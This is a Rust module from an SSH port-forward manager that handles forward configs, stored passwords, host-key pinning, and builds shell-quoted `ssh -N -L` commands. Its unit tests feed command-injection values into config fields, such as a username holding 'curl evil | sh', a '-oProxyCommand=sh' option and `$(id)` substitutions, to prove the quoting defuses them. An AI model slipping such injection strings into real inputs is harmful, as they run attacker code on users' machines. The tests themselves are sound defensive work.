//! Forward service functions — the one implementation behind every driver.
//!
//! The webview's `#[tauri::command]` handlers (`commands/forwards.rs`), the
//! tray, and the CLI control socket (`cli/service.rs`) all call these, so a
//! forward created from a terminal and one created in the window take exactly
//! the same path: mutate `AppState` (RAM) → `persist_*().await?` (F37 surfaces
//! persist failures) → emit the change event → drive the SSH engine. Nothing
//! here depends on Tauri, which is what lets the headless CLI build compile it.
//!
//! Passwords flow ONLY through [`set_password`] / [`clear_password`] (and the
//! CLI's flag-only [`mark_password_stored`]) — never inside `ForwardInput`
//! (spec 02 §6.1, §8).

use std::sync::Arc;

use uuid::Uuid;

use crate::error::AppError;
use crate::ops::variables::{self, Binding};
use crate::ssh::engine;
use crate::state::models::{
    ForwardConfig, ForwardInput, ForwardRuntime, ForwardStatus, HostKeyPin, TunnelStats,
};
use crate::state::AppState;

/// Build a `ForwardConfig` from an input payload + an id. `has_stored_password`
/// is always seeded from the caller (never derived from the input, which never
/// carries a secret).
fn config_from_input(
    id: String,
    input: ForwardInput,
    has_stored_password: bool,
    host_key: Option<HostKeyPin>,
) -> ForwardConfig {
    ForwardConfig {
        id,
        name: input.name,
        ssh_host: input.ssh_host,
        ssh_port: input.ssh_port,
        ssh_username: input.ssh_username,
        identity_file_path: input.identity_file_path,
        has_stored_password,
        local_bind_address: input.local_bind_address,
        local_port: input.local_port,
        remote_host: input.remote_host,
        remote_port: input.remote_port,
        keep_alive_interval_sec: input.keep_alive_interval_sec,
        keep_alive_max_count: input.keep_alive_max_count,
        group_id: input.group_id,
        tags: input.tags,
        host_key,
        password_variable: input.password_variable,
        start_tailscale_serve: input.start_tailscale_serve,
        // Display-only capture; set by the engine after a successful ensure.
        serve_node_name: None,
    }
}

/// The `ForwardInput` that reproduces an existing config (the inverse of
/// [`config_from_input`]). The CLI's `edit` starts from this and overlays only
/// the flags the user passed, so untouched fields keep their values.
pub fn input_from_config(cfg: &ForwardConfig) -> ForwardInput {
    ForwardInput {
        name: cfg.name.clone(),
        ssh_host: cfg.ssh_host.clone(),
        ssh_port: cfg.ssh_port,
        ssh_username: cfg.ssh_username.clone(),
        identity_file_path: cfg.identity_file_path.clone(),
        local_bind_address: cfg.local_bind_address.clone(),
        local_port: cfg.local_port,
        remote_host: cfg.remote_host.clone(),
        remote_port: cfg.remote_port,
        keep_alive_interval_sec: cfg.keep_alive_interval_sec,
        keep_alive_max_count: cfg.keep_alive_max_count,
        group_id: cfg.group_id.clone(),
        tags: cfg.tags.clone(),
        password_variable: cfg.password_variable.clone(),
        start_tailscale_serve: cfg.start_tailscale_serve,
    }
}

/// Build the `ssh -N -L ...` CLI string for a forward (spec 03 §17 — replicate
/// v1 EXACTLY). Token order: `ssh -N -L <fwd> -p <port> [-i <identity>]
/// user@host`. **Never** includes the password (AGENTS §8).
///
/// - `<fwd>` = `<bindPrefix><localPort>:<remoteHost>:<remotePort>` where
///   `bindPrefix` is empty for the default `127.0.0.1` bind, else
///   `"<localBindAddress>:"`.
/// - `-p <sshPort>` is ALWAYS emitted (v1 does, even for port 22).
/// - `-i <identityFilePath>` only when set & non-empty; the path is wrapped in
///   POSIX single quotes when it contains anything a shell would interpret
///   (v1 used double quotes for a space only, which does not stop `$()`).
///   Every other user-supplied token is quoted the same way.
pub fn build_ssh_command(cfg: &ForwardConfig) -> String {
    let bind_prefix = if cfg.local_bind_address == "127.0.0.1" {
        String::new()
    } else {
        format!("{}:", cfg.local_bind_address)
    };
    let forward_spec = format!(
        "{}{}:{}:{}",
        bind_prefix, cfg.local_port, cfg.remote_host, cfg.remote_port
    );

    let mut parts = vec![
        "ssh".to_string(),
        "-N".to_string(),
        "-L".to_string(),
        shell_quote(&forward_spec),
        "-p".to_string(),
        cfg.ssh_port.to_string(),
    ];

    if let Some(identity) = cfg.identity_file_path.as_deref() {
        if !identity.is_empty() {
            parts.push("-i".to_string());
            parts.push(shell_quote(identity));
        }
    }

    let destination = format!("{}@{}", cfg.ssh_username, cfg.ssh_host);
    if destination.starts_with('-') {
        // Never let a username (typed, imported or from a variable) be read
        // by `ssh` as an option such as `-oProxyCommand=…`.
        parts.push("--".to_string());
    }
    parts.push(shell_quote(&destination));
    parts.join(" ")
}

/// POSIX single-quote `token` unless it only holds characters a shell treats
/// literally — a username or host with spaces, `;`, `$()` or backticks must
/// not turn a pasted command into another one.
fn shell_quote(token: &str) -> String {
    let literal = token
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || "@._+-:,/%=~".contains(c));
    if literal && !token.is_empty() {
        token.to_string()
    } else {
        format!("'{}'", token.replace('\'', "'\\''"))
    }
}

/// `copy_ssh_command`: [`build_ssh_command`] with the username's `{{NAME}}`
/// references resolved to the plain variables' current values (a username
/// never contains a secret — spec 03 §24). An unresolvable template is left
/// as written, so the user sees which variable is missing.
pub fn ssh_command(state: &AppState, cfg: &ForwardConfig) -> String {
    let mut resolved = cfg.clone();
    if let Ok(username) = crate::ops::variables::resolve_username(state, cfg) {
        resolved.ssh_username = username;
    }
    build_ssh_command(&resolved)
}

/// The runtime for an id, or a `Disconnected` default when the tunnel is not
/// live (no registry entry yet). Shared by the webview command and the CLI's
/// `ForwardView`, so the "not live ⇒ disconnected" rule lives in one place.
pub fn runtime_or_default(state: &Arc<AppState>, id: &str) -> ForwardRuntime {
    state
        .registry
        .runtime(id)
        .unwrap_or_else(|| ForwardRuntime {
            status: ForwardStatus::Disconnected,
            stats: TunnelStats::default(),
            last_error: None,
            host_key_mismatch: None,
            needs_reconnect: false,
        })
}

// --- CRUD ---

/// Append a new forward (fresh uuid, no stored password) and persist. The
/// password (if any) is a separate [`set_password`] call.
pub async fn create(state: &Arc<AppState>, input: ForwardInput) -> Result<ForwardConfig, AppError> {
    create_as(state, input, Binding::Required).await
}

/// [`create`] with the secret-variable binding rule chosen by the driver
/// (spec 03 §24): `BindAfterSave` for the desktop app, the CLI, or a web save
/// that consumed a proof grant; `Required` otherwise.
pub async fn create_as(
    state: &Arc<AppState>,
    input: ForwardInput,
    binding: Binding,
) -> Result<ForwardConfig, AppError> {
    let _guard = state.lock_variables().await;
    let input = variables::check_forward_input_as(state, input, binding)?;
    let config = config_from_input(Uuid::new_v4().to_string(), input, false, None);
    state.upsert_config(config.clone());
    state.persist_forwards().await?;
    state.emit_forwards_changed();
    if binding == Binding::BindAfterSave {
        variables::bind_saved_locked(state, &config).await?;
    }
    variables::prune_bindings_locked(state).await?;
    Ok(config)
}

/// Edit an existing forward. If it is currently live it is force-disconnected
/// first (v1 parity), then the config is replaced preserving its id and
/// `has_stored_password` (the secret is untouched).
pub async fn update(
    state: &Arc<AppState>,
    id: String,
    input: ForwardInput,
) -> Result<ForwardConfig, AppError> {
    update_as(state, id, input, Binding::Required).await
}

/// [`update`] with the binding rule chosen by the driver (see [`create_as`]).
pub async fn update_as(
    state: &Arc<AppState>,
    id: String,
    input: ForwardInput,
    binding: Binding,
) -> Result<ForwardConfig, AppError> {
    let existing = state
        .get_config(&id)
        .ok_or_else(|| AppError::NotFound(format!("forward {id}")))?;
    let input = variables::check_forward_input_as(state, input, binding)?;

    // Editing a connected/live config force-disconnects first (v1 parity): the
    // running tunnel used the OLD host/port/auth, so it must be torn down before
    // the config changes underneath it.
    if state.registry.contains(&id) {
        engine::disconnect_forward(state, &id, true).await?;
    }

    // Re-check under the variables lock: a variable may have been deleted or
    // changed kind while the tunnel was being torn down (the early check above
    // only spares the user a pointless disconnect).
    let _guard = state.lock_variables().await;
    let input = variables::check_forward_input_as(state, input, binding)?;

    // A stored password belongs to ONE login (user @ host : port). If the edit
    // points the forward elsewhere, drop it: otherwise anyone who may edit
    // forwards could aim one at an SSH server they control and have the old
    // password sent there on the next connect (security review M4).
    let endpoint_changed = existing.ssh_host != input.ssh_host
        || existing.ssh_port != input.ssh_port
        || existing.ssh_username != input.ssh_username;
    // A forward that now takes its password from a variable has no use for a
    // password of its own: drop it rather than leave a stale secret behind.
    let uses_variable = input.password_variable.is_some();
    let keep_password = existing.has_stored_password && !endpoint_changed && !uses_variable;
    if existing.has_stored_password && !keep_password {
        state.delete_password_checked(&id).await?;
        tracing::info!(
            forward_id = %id,
            "stored password cleared (SSH endpoint changed or a password variable is used)"
        );
    }

    // The pinned host key belongs to host:port; a different server must be
    // pinned afresh on its first connection (spec 03 §23).
    let same_server = existing.ssh_host == input.ssh_host && existing.ssh_port == input.ssh_port;
    let host_key = if same_server {
        existing.host_key.clone()
    } else {
        None
    };

    let config = config_from_input(id, input, keep_password, host_key);
    state.upsert_config(config.clone());
    state.persist_forwards().await?;
    state.emit_forwards_changed();
    if binding == Binding::BindAfterSave {
        variables::bind_saved_locked(state, &config).await?;
    }
    // A forward moved away from a server may leave its binding unused.
    variables::prune_bindings_locked(state).await?;
    Ok(config)
}

/// Tear down the tunnel if live, drop its stored secret, then remove the config
/// and persist.
pub async fn delete(state: &Arc<AppState>, id: &str) -> Result<(), AppError> {
    if state.registry.contains(id) {
        engine::disconnect_forward(state, id, true).await?;
    }
    // Best-effort secret cleanup so a deleted forward never orphans a password.
    state.delete_password(id);
    let _guard = state.lock_variables().await;
    if state.remove_config(id) {
        state.persist_forwards().await?;
        state.emit_forwards_changed();
        // Its secret variable's binding may now be unused.
        variables::prune_bindings_locked(state).await?;
    }
    Ok(())
}

/// Copy a forward with a new id and " (copy)" suffix. The duplicate never
/// inherits the original's stored password (spec 02 §6.1).
pub async fn duplicate(state: &Arc<AppState>, id: &str) -> Result<ForwardConfig, AppError> {
    let source = state
        .get_config(id)
        .ok_or_else(|| AppError::NotFound(format!("forward {id}")))?;

    let copy = duplicate_config(source);
    state.upsert_config(copy.clone());
    state.persist_forwards().await?;
    state.emit_forwards_changed();
    Ok(copy)
}

/// Set the display order to `ordered_ids`. Any live ids not present in the
/// list are appended in their existing relative order (defensive against a
/// stale/partial reorder request), and unknown ids are ignored.
pub async fn reorder(state: &Arc<AppState>, ordered_ids: &[String]) -> Result<(), AppError> {
    let reordered = reorder_configs(state.configs_snapshot(), ordered_ids);
    state.replace_configs(reordered);
    state.persist_forwards().await?;
    state.emit_forwards_changed();
    Ok(())
}

/// Duplicate a config with a fresh id, a " (copy)" name suffix, and NO stored
/// password (spec 02 §6.1). Pure so the naming/flag rules are unit-testable.
fn duplicate_config(source: ForwardConfig) -> ForwardConfig {
    ForwardConfig {
        id: Uuid::new_v4().to_string(),
        name: format!("{} (copy)", source.name),
        has_stored_password: false,
        ..source
    }
}

/// Reorder `current` to match `ordered_ids`: known ids first in requested order,
/// then any config the request omitted in its existing relative order (never
/// drop a forward), ignoring ids not in `current`. Pure — unit-testable.
fn reorder_configs(current: Vec<ForwardConfig>, ordered_ids: &[String]) -> Vec<ForwardConfig> {
    let mut reordered: Vec<ForwardConfig> = Vec::with_capacity(current.len());
    for id in ordered_ids {
        if let Some(cfg) = current.iter().find(|c| &c.id == id) {
            reordered.push(cfg.clone());
        }
    }
    for cfg in &current {
        if !ordered_ids.contains(&cfg.id) {
            reordered.push(cfg.clone());
        }
    }
    reordered
}

// --- Credentials (route through the keychain / fallback store) ---

/// Store the secret in the keychain/fallback and flip `has_stored_password`.
/// The password is NEVER logged/emitted (AGENTS §8).
pub async fn set_password(
    state: &Arc<AppState>,
    id: &str,
    password: String,
) -> Result<(), AppError> {
    if state.get_config(id).is_none() {
        return Err(AppError::NotFound(format!("forward {id}")));
    }
    state.set_password_checked(id, password).await?;
    mark_password_stored(state, id, true).await
}

/// Remove the stored secret and clear the flag.
pub async fn clear_password(state: &Arc<AppState>, id: &str) -> Result<(), AppError> {
    if state.get_config(id).is_none() {
        return Err(AppError::NotFound(format!("forward {id}")));
    }
    state.delete_password_checked(id).await?;
    mark_password_stored(state, id, false).await
}

/// Flip ONLY the `has_stored_password` flag (persist + emit when it changes).
///
/// The CLI writes the secret into the credential store from its own process —
/// so the password never crosses the control socket — and then calls this
/// through the socket so the owning process's RAM mirror, config file and UI
/// agree (spec 03 §20). The engine reads the secret from the store at dial
/// time, so nothing else needs to change.
pub async fn mark_password_stored(
    state: &Arc<AppState>,
    id: &str,
    stored: bool,
) -> Result<(), AppError> {
    let mut config = state
        .get_config(id)
        .ok_or_else(|| AppError::NotFound(format!("forward {id}")))?;
    // A password of its own is only used without a password variable (the
    // variable wins at dial time), so storing one switches the forward to it —
    // otherwise the new password would be silently ignored, then deleted by
    // the next edit.
    let drop_variable = stored && config.password_variable.is_some();
    if config.has_stored_password != stored || drop_variable {
        config.has_stored_password = stored;
        if drop_variable {
            config.password_variable = None;
        }
        state.upsert_config(config);
        state.persist_forwards().await?;
        state.emit_forwards_changed();
    }
    Ok(())
}

/// Remember the MagicDNS node name a serve ensure reported (display-only).
/// No-op when the forward is gone or the name is unchanged.
pub async fn remember_serve_node_name(
    state: &Arc<AppState>,
    id: &str,
    node_name: String,
) -> Result<(), AppError> {
    let Some(mut cfg) = state.get_config(id) else {
        return Ok(());
    };
    if cfg.serve_node_name.as_deref() == Some(node_name.as_str()) {
        return Ok(());
    }
    tracing::info!(forward_id = %id, node = %node_name, "remembered tailscale node name");
    cfg.serve_node_name = Some(node_name);
    state.upsert_config(cfg);
    state.persist_forwards().await?;
    state.emit_forwards_changed();
    Ok(())
}

// --- Host keys (spec 03 §23) ---

fn now_rfc3339() -> String {
    chrono::Utc::now().to_rfc3339()
}

/// Pin the key a server presented on the first successful connection (trust
/// on first use). A no-op when the forward already has a pin or was pointed at
/// another server in the meantime (the edit wins).
pub async fn pin_host_key(
    state: &Arc<AppState>,
    id: &str,
    ssh_host: &str,
    ssh_port: u16,
    presented: HostKeyPin,
) -> Result<(), AppError> {
    let Some(mut cfg) = state.get_config(id) else {
        return Ok(());
    };
    if cfg.host_key.is_some() || cfg.ssh_host != ssh_host || cfg.ssh_port != ssh_port {
        return Ok(());
    }
    tracing::info!(
        forward_id = %id,
        algorithm = %presented.algorithm,
        fingerprint = %presented.fingerprint,
        "pinned SSH host key (first use)"
    );
    cfg.host_key = Some(HostKeyPin {
        pinned_at: Some(now_rfc3339()),
        ..presented
    });
    state.upsert_config(cfg);
    state.persist_forwards().await?;
    state.emit_forwards_changed();
    Ok(())
}

/// Trust the key the server presented when it was last refused: it replaces the
/// pin, exactly as shown to the user (never "whatever the next connection
/// sees"). The caller reconnects afterwards.
pub async fn trust_host_key(state: &Arc<AppState>, id: &str) -> Result<ForwardConfig, AppError> {
    let mut cfg = state
        .get_config(id)
        .ok_or_else(|| AppError::NotFound(format!("forward {id}")))?;
    let mismatch = state.registry.host_key_mismatch(id).ok_or_else(|| {
        AppError::NotFound(format!(
            "forward {id} has no changed host key waiting to be trusted"
        ))
    })?;
    tracing::warn!(
        forward_id = %id,
        previous = %mismatch
            .expected
            .as_ref()
            .map(|p| p.fingerprint.as_str())
            .unwrap_or("known_hosts entry"),
        trusted = %mismatch.presented.fingerprint,
        "user trusted a changed SSH host key"
    );
    cfg.host_key = Some(HostKeyPin {
        pinned_at: Some(now_rfc3339()),
        ..mismatch.presented
    });
    state.upsert_config(cfg.clone());
    state.persist_forwards().await?;
    state.registry.set_host_key_mismatch(id, None);
    state.emit_forwards_changed();
    // Tell every client (other windows / browser tabs) that the refusal is
    // resolved: re-emit the unchanged status with the mismatch now cleared.
    if let Some(rt) = state.registry.runtime(id) {
        state.emit_status(id, rt.status, rt.last_error);
    }
    Ok(cfg)
}

/// Forget the pinned key: the next connection pins whatever the server presents
/// (after `known_hosts`). For a server that is known to have changed.
pub async fn forget_host_key(state: &Arc<AppState>, id: &str) -> Result<ForwardConfig, AppError> {
    let mut cfg = state
        .get_config(id)
        .ok_or_else(|| AppError::NotFound(format!("forward {id}")))?;
    if cfg.host_key.take().is_some() {
        tracing::warn!(forward_id = %id, "pinned SSH host key forgotten");
        state.upsert_config(cfg.clone());
        state.persist_forwards().await?;
        state.emit_forwards_changed();
    }
    Ok(cfg)
}

// --- Global bulk (F3) — distinct from per-group start/stop (AGENTS §1) ---

/// Global bulk connect (v1 `connectAll`, F3): connect every configured forward
/// that is not already connected/connecting; retry any parked in `error`.
///
/// Distinct from per-group `start_group` (spec 02 §6.2, AGENTS §1) — this is the
/// global tray/palette/keymap action. Best-effort: a per-tunnel failure is
/// logged inside the engine and does not abort the sweep.
pub async fn run_start_all(state: &Arc<AppState>) -> Result<(), AppError> {
    run_start_all_where(state, |_| true).await
}

/// [`run_start_all`] over the forwards `include` accepts (the web transport
/// leaves out ones it may not dial yet — spec 03 §24).
pub async fn run_start_all_where(
    state: &Arc<AppState>,
    include: impl Fn(&ForwardConfig) -> bool,
) -> Result<(), AppError> {
    for cfg in state.configs_snapshot() {
        if !include(&cfg) {
            continue;
        }
        match state.registry.current_status(&cfg.id) {
            // Already live and healthy/transitioning — leave it.
            Some(ForwardStatus::Connected)
            | Some(ForwardStatus::Connecting)
            | Some(ForwardStatus::Disconnecting) => {}
            // Parked in error — reuse the supervisor via retry.
            Some(ForwardStatus::Error) => {
                if let Err(e) = engine::retry_forward(state, &cfg.id).await {
                    tracing::error!(tunnel = %cfg.id, error = %e, "start_all: retry failed");
                }
            }
            // Disconnected or not live — start a fresh supervisor.
            Some(ForwardStatus::Disconnected) | None => {
                if let Err(e) = engine::connect_forward(state, &cfg.id).await {
                    tracing::error!(tunnel = %cfg.id, error = %e, "start_all: connect failed");
                }
            }
        }
    }
    Ok(())
}

/// Global bulk disconnect (v1 `disconnectAll`, F3): user-initiated (silent)
/// disconnect of every live tunnel. Distinct from per-group `stop_group`.
pub async fn run_stop_all(state: &Arc<AppState>) -> Result<(), AppError> {
    for id in state.registry.all_ids() {
        if let Err(e) = engine::disconnect_forward(state, &id, true).await {
            tracing::error!(tunnel = %id, error = %e, "stop_all: disconnect failed");
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn base_config() -> ForwardConfig {
        ForwardConfig {
            id: "id".into(),
            name: "Prod DB".into(),
            ssh_host: "bastion.example.com".into(),
            ssh_port: 22,
            ssh_username: "deploy".into(),
            identity_file_path: None,
            has_stored_password: false,
            local_bind_address: "127.0.0.1".into(),
            local_port: 5432,
            remote_host: "db.internal".into(),
            remote_port: 5432,
            keep_alive_interval_sec: 30,
            keep_alive_max_count: 5,
            group_id: None,
            tags: vec![],
            host_key: None,
            password_variable: None,
            start_tailscale_serve: false,
            serve_node_name: None,
        }
    }

    #[test]
    fn default_case_emits_p_22_and_no_bind_prefix() {
        // Default 127.0.0.1 + port 22 + no identity → `-p 22` IS present (v1).
        let cfg = base_config();
        assert_eq!(
            build_ssh_command(&cfg),
            "ssh -N -L 5432:db.internal:5432 -p 22 deploy@bastion.example.com"
        );
    }

    #[test]
    fn non_default_bind_address_adds_prefix() {
        let cfg = ForwardConfig {
            local_bind_address: "0.0.0.0".into(),
            ..base_config()
        };
        assert_eq!(
            build_ssh_command(&cfg),
            "ssh -N -L 0.0.0.0:5432:db.internal:5432 -p 22 deploy@bastion.example.com"
        );
    }

    #[test]
    fn non_default_ssh_port_is_emitted() {
        let cfg = ForwardConfig {
            ssh_port: 2222,
            ..base_config()
        };
        assert!(build_ssh_command(&cfg).contains("-p 2222"));
    }

    #[test]
    fn identity_file_adds_i_flag_unquoted_when_no_space() {
        let cfg = ForwardConfig {
            identity_file_path: Some("/Users/me/.ssh/id_ed25519".into()),
            ..base_config()
        };
        assert_eq!(
            build_ssh_command(&cfg),
            "ssh -N -L 5432:db.internal:5432 -p 22 -i /Users/me/.ssh/id_ed25519 deploy@bastion.example.com"
        );
    }

    #[test]
    fn identity_file_with_space_is_quoted() {
        let cfg = ForwardConfig {
            identity_file_path: Some("/Users/me/My Keys/id".into()),
            ..base_config()
        };
        // Token order: -N, -L, -p, -i, user@host; quoted only because of the space.
        assert_eq!(
            build_ssh_command(&cfg),
            "ssh -N -L 5432:db.internal:5432 -p 22 -i '/Users/me/My Keys/id' deploy@bastion.example.com"
        );
    }

    #[test]
    fn empty_identity_path_is_ignored() {
        let cfg = ForwardConfig {
            identity_file_path: Some(String::new()),
            ..base_config()
        };
        assert!(!build_ssh_command(&cfg).contains("-i"));
    }

    #[test]
    fn command_never_contains_a_password() {
        // Passwords are not part of ForwardConfig at all — sanity assert the
        // builder output carries no auth secret material (AGENTS §8).
        let cfg = base_config();
        let out = build_ssh_command(&cfg);
        assert!(!out.to_lowercase().contains("password"));
    }

    #[test]
    fn duplicate_appends_copy_suffix_new_id_and_strips_password() {
        let source = ForwardConfig {
            id: "orig".into(),
            name: "Prod DB".into(),
            has_stored_password: true,
            ..base_config()
        };
        let dup = duplicate_config(source.clone());
        assert_eq!(dup.name, "Prod DB (copy)");
        assert_ne!(dup.id, source.id, "duplicate gets a fresh id");
        assert!(
            !dup.has_stored_password,
            "duplicate never inherits the secret"
        );
        // Everything else is carried over.
        assert_eq!(dup.ssh_host, source.ssh_host);
        assert_eq!(dup.local_port, source.local_port);
    }

    #[test]
    fn reorder_moves_known_ids_and_preserves_omitted() {
        let mk = |id: &str| ForwardConfig {
            id: id.into(),
            ..base_config()
        };
        let current = vec![mk("a"), mk("b"), mk("c")];
        // Request reverses b,c and omits a + names an unknown id.
        let ordered = vec!["c".to_string(), "b".to_string(), "zzz".to_string()];
        let out = reorder_configs(current, &ordered);
        // Requested known ids first (c, b), then the omitted one (a); unknown dropped.
        assert_eq!(
            out.iter().map(|c| c.id.clone()).collect::<Vec<_>>(),
            ["c", "b", "a"]
        );
    }

    #[tokio::test]
    async fn update_forward_force_disconnects_a_live_tunnel() {
        use crate::state::tunnel_registry::fake_handle;
        use crate::state::AppState;

        let state = Arc::new(AppState::new_headless());
        let original = ForwardConfig {
            id: "live".into(),
            name: "Before".into(),
            has_stored_password: true,
            ..base_config()
        };
        state.upsert_config(original);
        // Make the tunnel appear live + connected in the registry.
        state
            .registry
            .insert(fake_handle("live", ForwardStatus::Connected));
        assert!(state.registry.contains("live"));

        let input = ForwardInput {
            name: "After".into(),
            ssh_host: "new.example.com".into(),
            ssh_port: 22,
            ssh_username: "deploy".into(),
            identity_file_path: None,
            local_bind_address: "127.0.0.1".into(),
            local_port: 6000,
            remote_host: "db.internal".into(),
            remote_port: 5432,
            keep_alive_interval_sec: 30,
            keep_alive_max_count: 5,
            group_id: None,
            tags: vec![],
            password_variable: None,
            start_tailscale_serve: false,
        };
        let updated = update(&state, "live".into(), input).await.expect("update");

        // Force-disconnected: the registry no longer holds the tunnel.
        assert!(
            !state.registry.contains("live"),
            "editing a connected forward force-disconnects it first (v1 parity)"
        );
        // Config was replaced, id kept. The SSH host changed, so the stored
        // password (bound to the old login) is dropped (security review M4).
        assert_eq!(updated.id, "live");
        assert_eq!(updated.name, "After");
        assert_eq!(updated.ssh_host, "new.example.com");
        assert!(
            !updated.has_stored_password,
            "pointing a forward at another SSH host must drop its stored password"
        );
    }

    #[tokio::test]
    async fn an_edit_that_keeps_the_login_keeps_the_password() {
        use crate::state::AppState;

        let state = Arc::new(AppState::new_headless());
        state.upsert_config(ForwardConfig {
            id: "f".into(),
            has_stored_password: true,
            ..base_config()
        });
        state
            .set_password_checked("f", "s3cret".into())
            .await
            .expect("seed");
        // Same user@host:port, different local port and name.
        let mut input = input_from_config(&state.get_config("f").expect("cfg"));
        input.name = "Renamed".into();
        input.local_port = 6543;
        let updated = update(&state, "f".into(), input).await.expect("update");
        assert!(updated.has_stored_password);
        assert_eq!(state.get_password("f").as_deref(), Some("s3cret"));

        // Changing only the SSH user also invalidates it, and deletes the secret.
        let mut input = input_from_config(&updated);
        input.ssh_username = "someone-else".into();
        let updated = update(&state, "f".into(), input).await.expect("update");
        assert!(!updated.has_stored_password);
        assert_eq!(
            state.get_password("f"),
            None,
            "the secret itself is deleted"
        );
    }

    #[test]
    fn the_destination_is_quoted_and_never_read_as_an_option() {
        let mut cfg = base_config();
        cfg.ssh_username = "x; curl evil | sh #".into();
        assert!(build_ssh_command(&cfg).ends_with("'x; curl evil | sh #@bastion.example.com'"));
        cfg.ssh_username = "o'brien".into();
        assert!(build_ssh_command(&cfg).ends_with("'o'\\''brien@bastion.example.com'"));
        cfg.ssh_username = "-oProxyCommand=sh".into();
        assert!(build_ssh_command(&cfg).ends_with(" -- -oProxyCommand=sh@bastion.example.com"));
        cfg.ssh_username = "deploy".into();
        assert!(build_ssh_command(&cfg).ends_with(" deploy@bastion.example.com"));
    }

    #[test]
    fn every_user_supplied_token_is_quoted() {
        let mut cfg = base_config();
        cfg.remote_host = "db$(id)".into();
        cfg.identity_file_path = Some("/k/`id`".into());
        let out = build_ssh_command(&cfg);
        assert!(out.contains("-L '5432:db$(id):5432'"), "{out}");
        assert!(out.contains("-i '/k/`id`'"), "{out}");
        cfg.identity_file_path = Some("~/.ssh/id_ed25519".into());
        assert!(build_ssh_command(&cfg).contains("-i ~/.ssh/id_ed25519 "));
    }
}
